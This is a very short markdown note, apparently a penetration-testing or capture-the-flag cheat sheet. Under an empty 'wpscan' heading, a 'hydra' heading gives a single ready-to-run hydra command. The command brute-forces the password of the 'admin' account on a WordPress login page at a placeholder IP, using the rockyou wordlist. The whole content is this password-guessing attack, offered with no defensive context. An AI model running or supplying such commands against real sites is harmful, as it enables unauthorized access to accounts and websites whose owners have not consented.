# wpscan

# hydra
```
hydra -l admin -P /usr/share/wordlists/rockyou.txt <IP_ADDRESS> http-post-form "/wp-login.php:log=^USER^&pwd=^PASS^&submit=Submit:Incorrect"
```